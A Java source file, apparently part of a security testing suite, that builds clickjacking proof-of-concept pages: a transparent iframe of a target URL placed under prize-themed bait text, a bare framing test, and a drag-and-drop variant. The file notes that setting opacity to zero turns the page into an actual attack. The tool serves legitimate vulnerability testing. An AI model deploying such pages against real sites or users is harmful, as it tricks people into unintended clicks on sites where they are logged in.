package com.ironsuite.core.tools;

/**
 * Clickjacking Proof-of-Concept HTML generator.
 * Creates iframe-based PoC pages demonstrating clickjacking vulnerabilities.
 */
public class ClickjackPocGenerator {

    public record ClickjackConfig(
            String targetUrl,
            int iframeOpacity,       // 0-100 (percentage)
            int overlayX,            // pixel offset for bait button
            int overlayY,
            String baitText,
            boolean fullPageOverlay
    ) {}

    /**
     * Generate a clickjacking PoC HTML page.
     */
    public static String generate(ClickjackConfig config) {
        double opacity = config.iframeOpacity() / 100.0;
        return """
                <!DOCTYPE html>
                <html>
                <head>
                    <title>IronSuite Clickjacking PoC</title>
                    <style>
                        * { margin: 0; padding: 0; box-sizing: border-box; }
                        body { font-family: 'Segoe UI', Arial, sans-serif; background: #1a1a2e; color: #e0e0e0;
                               overflow: hidden; height: 100vh; }
                
                        /* Bait layer — what the user sees */
                        .bait-layer {
                            position: absolute; z-index: 1; width: 100%%; height: 100%%;
                            display: flex; flex-direction: column; justify-content: center; align-items: center;
                        }
                        .bait-layer h1 { color: #00d2ff; margin-bottom: 20px; font-size: 36px; }
                        .bait-layer p { color: #a0a0b0; margin-bottom: 30px; font-size: 16px; }
                        .bait-btn {
                            position: absolute; left: %dpx; top: %dpx;
                            background: linear-gradient(135deg, #00e676, #00d2ff); color: #1a1a2e;
                            border: none; padding: 15px 40px; border-radius: 8px; font-size: 18px;
                            font-weight: 700; cursor: pointer; box-shadow: 0 4px 20px rgba(0,210,255,0.3);
                        }
                        .bait-btn:hover { transform: scale(1.05); }
                
                        /* Target iframe — transparent overlay */
                        .target-frame {
                            position: absolute; z-index: 2; top: 0; left: 0;
                            width: 100%%; height: 100%%; border: none;
                            opacity: %.2f;
                        }
                
                        /* Controls */
                        .controls {
                            position: fixed; bottom: 20px; left: 20px; z-index: 100;
                            background: rgba(22, 33, 62, 0.95); padding: 16px 24px; border-radius: 8px;
                            border: 1px solid #0f3460; font-size: 13px;
                        }
                        .controls label { display: block; margin: 6px 0; color: #a0a0b0; }
                        .controls input[type="range"] { width: 200px; }
                        .controls code { background: #0f3460; padding: 2px 6px; border-radius: 3px; color: #00d2ff; }
                    </style>
                </head>
                <body>
                
                <!-- Bait layer (visible to victim) -->
                <div class="bait-layer">
                    <h1>🎁 Congratulations!</h1>
                    <p>You've won a special prize. Click the button below to claim it!</p>
                    <button class="bait-btn">%s</button>
                </div>
                
                <!-- Target site iframe (transparent overlay) -->
                <iframe class="target-frame" id="targetFrame" src="%s"></iframe>
                
                <!-- PoC Controls -->
                <div class="controls">
                    <strong style="color: #00d2ff;">🛡️ IronSuite Clickjacking PoC</strong>
                    <label>
                        Opacity: <input type="range" id="opSlider" min="0" max="100" value="%d"
                            oninput="document.getElementById('targetFrame').style.opacity = this.value/100; document.getElementById('opVal').textContent = this.value">
                        <span id="opVal">%d</span>%%
                    </label>
                    <label>Target: <code>%s</code></label>
                    <label>
                        <em>Set opacity to 0 for actual attack. Increase to see the overlaid page.</em>
                    </label>
                </div>
                
                </body>
                </html>
                """.formatted(
                config.overlayX(), config.overlayY(), opacity,
                escHtml(config.baitText()),
                escHtml(config.targetUrl()),
                config.iframeOpacity(), config.iframeOpacity(),
                escHtml(config.targetUrl())
        );
    }

    /**
     * Generate a minimal clickjacking test (just an iframe, no bait).
     */
    public static String generateMinimal(String targetUrl) {
        return """
                <!DOCTYPE html>
                <html>
                <head><title>Clickjacking Test</title></head>
                <body style="margin:0">
                <iframe src="%s" style="width:100%%;height:100vh;border:none"></iframe>
                <!-- If this page renders the target, it is vulnerable to clickjacking -->
                </body>
                </html>
                """.formatted(escHtml(targetUrl));
    }

    /**
     * Generate a drag-and-drop clickjacking PoC.
     */
    public static String generateDragDrop(String targetUrl, String dragText) {
        return """
                <!DOCTYPE html>
                <html>
                <head>
                    <title>Drag & Drop Clickjacking PoC</title>
                    <style>
                        body { font-family: Arial; background: #1a1a2e; color: #e0e0e0; padding: 40px; }
                        .drag-source { background: #0f3460; padding: 20px; border-radius: 8px;
                                       cursor: grab; display: inline-block; margin: 20px; color: #00d2ff; }
                        iframe { width: 600px; height: 400px; opacity: 0.3; border: 2px solid #0f3460; }
                    </style>
                </head>
                <body>
                    <h2>Drag the item below into the box:</h2>
                    <div class="drag-source" draggable="true" 
                         ondragstart="event.dataTransfer.setData('text/plain', '%s')">
                        📦 %s
                    </div>
                    <br>
                    <iframe src="%s"></iframe>
                </body>
                </html>
                """.formatted(escHtml(dragText), escHtml(dragText), escHtml(targetUrl));
    }

    private static String escHtml(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                .replace("\"", "&quot;").replace("'", "&#39;");
    }
}
